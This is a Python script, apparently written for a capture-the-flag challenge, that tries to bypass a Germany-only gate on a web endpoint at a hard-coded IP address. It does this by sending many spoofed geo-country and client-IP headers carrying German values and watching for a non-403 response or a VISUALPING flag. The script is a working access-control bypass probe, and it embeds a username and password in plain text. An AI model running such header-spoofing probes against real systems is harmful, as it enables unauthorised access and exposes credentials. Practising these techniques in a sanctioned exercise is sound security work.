#!/usr/bin/env python3
"""
Break the /status/eu-region/ gate. Body says: visible only to Germany region.

Our first pass tried the usual proxy headers and all got 403, so the server
keys off a *different* header. This widens the net: many geo-header names, each
with several DE value formats, plus known German IPs on IP-style headers. Any
response that isn't 403 (or contains a flag) is the winner.

Usage:
    python3 region_probe2.py
"""
import re
import requests

URL = "http://54.214.7.161/status/eu-region/"
AUTH = ("hiroki.takaya", "6367271b9230ea306837")
FLAG = re.compile(r"VISUALPING\{[0-9a-fA-F]{16}\}")

# Header names servers use to carry a resolved country code.
COUNTRY_HEADERS = [
    "X-Geo-Country", "X-GeoIP-Country", "GeoIP-Country-Code",
    "X-Country-Code", "X-Country", "X-Geo", "X-Geo-Country-Code",
    "CF-IPCountry", "CloudFront-Viewer-Country", "X-AppEngine-Country",
    "X-Forwarded-Country", "X-Region", "X-Geo-Region", "Country",
    "X-Client-Country", "X-User-Country", "X-Location-Country",
]
# Value formats to try for "Germany".
DE_VALUES = ["DE", "de", "Germany", "GER", "DEU"]

# Real German IP ranges (Deutsche Telekom / Hetzner etc.) on IP-style headers.
DE_IPS = ["88.198.0.1", "84.200.69.80", "46.4.0.1", "217.0.0.1"]
IP_HEADERS = ["X-Forwarded-For", "X-Real-IP", "True-Client-IP",
              "Client-IP", "X-Client-IP", "X-Originating-IP"]


def hit(headers, label, found):
    try:
        r = requests.get(URL, auth=AUTH, headers=headers, timeout=15)
    except requests.RequestException as e:
        print(f"  ERR {label}: {e}")
        return False
    body_flags = FLAG.findall(r.text)
    hdr_flags = FLAG.findall("\n".join(f"{k}: {v}" for k, v in r.headers.items()))
    flags = body_flags + hdr_flags
    interesting = r.status_code != 403 or flags
    if interesting:
        print(f"  *** [{r.status_code}] {label}  ({len(r.content)}B)")
        for f in flags:
            found.add(f)
            print(f"        FLAG: {f}")
        if r.status_code != 403:
            print("        --- body ---")
            print("        " + r.text[:1200].replace("\n", "\n        "))
    return interesting


def main():
    found = set()
    tried = 0

    # 1) country-code headers x value formats
    for name in COUNTRY_HEADERS:
        for val in DE_VALUES:
            tried += 1
            if hit({name: val}, f"{name}={val}", found):
                pass

    # 2) IP headers with German IPs
    for name in IP_HEADERS:
        for ip in DE_IPS:
            tried += 1
            hit({name: ip}, f"{name}={ip}", found)

    print("\n" + "=" * 60)
    print(f"Tried {tried} header combos.")
    if found:
        print(f"FLAGS: {len(found)}")
        for f in sorted(found):
            print("  " + f)
    else:
        print("Everything still 403. The gate may key off something else —\n"
              "check the response headers of a WORKING page for a hint, or the\n"
              "CSS/JS for how 'region' is set. Paste results and we'll adjust.")


if __name__ == "__main__":
    main()